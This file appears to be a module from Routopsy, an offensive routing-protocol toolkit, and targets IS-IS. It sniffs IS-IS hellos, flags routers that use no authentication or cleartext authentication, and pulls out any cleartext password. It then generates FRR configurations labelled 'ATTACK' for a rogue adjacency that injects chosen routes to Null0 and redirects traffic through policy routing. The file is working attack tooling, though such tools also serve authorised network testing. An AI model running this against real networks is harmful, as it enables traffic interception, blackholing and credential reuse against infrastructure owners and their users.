from scapy.all import *
from scapy.contrib.isis import (
    ISIS_L1_LAN_Hello, ISIS_L2_LAN_Hello, ISIS_AreaTlv,
    ISIS_IpInterfaceAddressTlv, ISIS_AuthenticationTlv,
)

load_contrib('isis')

import sys
sys.path.append("..")

from routopsy.state import user_var
from routopsy import utility


def _get_hello(packet):
    """Return the IS-IS LAN hello layer and its level (1 or 2), or (None, None)."""
    if packet.haslayer(ISIS_L1_LAN_Hello):
        return packet[ISIS_L1_LAN_Hello], 1
    if packet.haslayer(ISIS_L2_LAN_Hello):
        return packet[ISIS_L2_LAN_Hello], 2
    return None, None


def _find_tlv(hello, tlv_cls):
    for tlv in hello.tlvs:
        if isinstance(tlv, tlv_cls):
            return tlv
    return None


def detect_if_vulnerable(packet):
    # IS-IS adjacencies carry no authentication unless an Authentication TLV
    # (10) is present. A hello without one (or with cleartext auth) lets a rogue
    # IS establish an adjacency and inject reachability.
    hello, _level = _get_hello(packet)
    if hello is None:
        return False

    auth = _find_tlv(hello, ISIS_AuthenticationTlv)
    if auth is None:
        return True
    # authtype 1 is cleartext; still abusable (reuse the password), anything
    # else (e.g. HMAC-MD5) we treat as not trivially abusable here.
    return auth.authtype == 1


def _ip_from_hello(hello):
    tlv = _find_tlv(hello, ISIS_IpInterfaceAddressTlv)
    if tlv is not None and tlv.addresses:
        return tlv.addresses[0]
    return None


def _area_from_hello(hello):
    tlv = _find_tlv(hello, ISIS_AreaTlv)
    if tlv is not None and tlv.areas:
        return str(tlv.areas[0].areaid)
    return '49.0001'


def get_packet_data(packet):
    hello, level = _get_hello(packet)
    # IS-IS rides directly on 802.3/LLC, so the frame is a Dot3 layer, not Ether;
    # read the MACs off the outer frame rather than assuming an 'Ethernet' layer.
    source_mac = packet.src
    destination_mac = packet.dst
    system_id = hello.sourceid
    holding_time = hello.holdingtime
    source_ip = _ip_from_hello(hello)
    area = _area_from_hello(hello)

    auth = _find_tlv(hello, ISIS_AuthenticationTlv)
    authtype = auth.authtype if auth is not None else None
    authdata = None
    if authtype == 1:
        try:
            authdata = auth.password.decode('ascii', 'ignore').rstrip('\x00')
        except Exception:
            authdata = None

    return source_mac, source_ip, destination_mac, system_id, area, holding_time, level, authtype, authdata


def _system_id_from_ip(ip):
    """Derive a 6-byte IS-IS system ID from an IPv4 address (zero-pad each octet
    to 3 digits and regroup into 3 x 2-byte chunks), e.g. 10.30.30.254 ->
    0100.3003.0254. Deterministic and unique per attacker interface."""
    octets = (ip or '0.0.0.0').split('.')
    padded = ''.join(o.zfill(3) for o in octets)
    return '{}.{}.{}'.format(padded[0:4], padded[4:8], padded[8:12])


def build_configurations(packet):
    iface = user_var.interface
    our_ip = utility.get_ip_address_from_interface(iface)
    system_id = _system_id_from_ip(our_ip)
    level_tag = 'level-2-only' if packet.level == 2 else 'level-1'
    redistribute_level = 'level-2' if packet.level == 2 else 'level-1'

    isisd_config = '!\n'
    isisd_config += 'interface {}\n'.format(iface)
    isisd_config += ' ip router isis ATTACK\n'
    isisd_config += ' isis circuit-type {}\n'.format(level_tag)
    if packet.authtype == 1 and packet.authdata:
        isisd_config += ' isis password clear {}\n'.format(packet.authdata)
    isisd_config += '!\n'
    isisd_config += 'router isis ATTACK\n'
    isisd_config += ' net {}.{}.00\n'.format(packet.area, system_id)
    isisd_config += ' is-type {}\n'.format(level_tag)

    staticd_config = ''
    pbrd_config = ''

    if user_var.inject or user_var.redirect:
        count = 0

        isisd_config += ' redistribute ipv4 static {}\n'.format(redistribute_level)

        staticd_config += '!\n'
        pbrd_config += '!\n'
        pbrd_config += 'interface {}\n'.format(iface)
        pbrd_config += ' pbr-policy PBRMAP\n'

        for ip in user_var.ipaddress:
            staticd_config += 'ip route {} Null0\n'.format(ip)
            count += 1
            pbrd_config += '!\n'
            pbrd_config += 'pbr-map PBRMAP seq {}\n'.format(count)
            pbrd_config += ' match dst-ip {}\n'.format(ip)
            pbrd_config += ' set nexthop {}\n'.format(utility.get_default_gateway())

        for ip in user_var.redirectaddresses:
            staticd_config += 'ip route {} Null0\n'.format(ip)
            count += 1
            pbrd_config += '!\n'
            pbrd_config += 'pbr-map PBRMAP seq {}\n'.format(count)
            pbrd_config += ' match dst-ip {}\n'.format(ip)
            pbrd_config += ' set nexthop {}\n'.format(utility.get_default_gateway())

    isisd_config += '!\n'
    staticd_config += '!\n'
    pbrd_config += '!\n'

    return isisd_config, staticd_config, pbrd_config
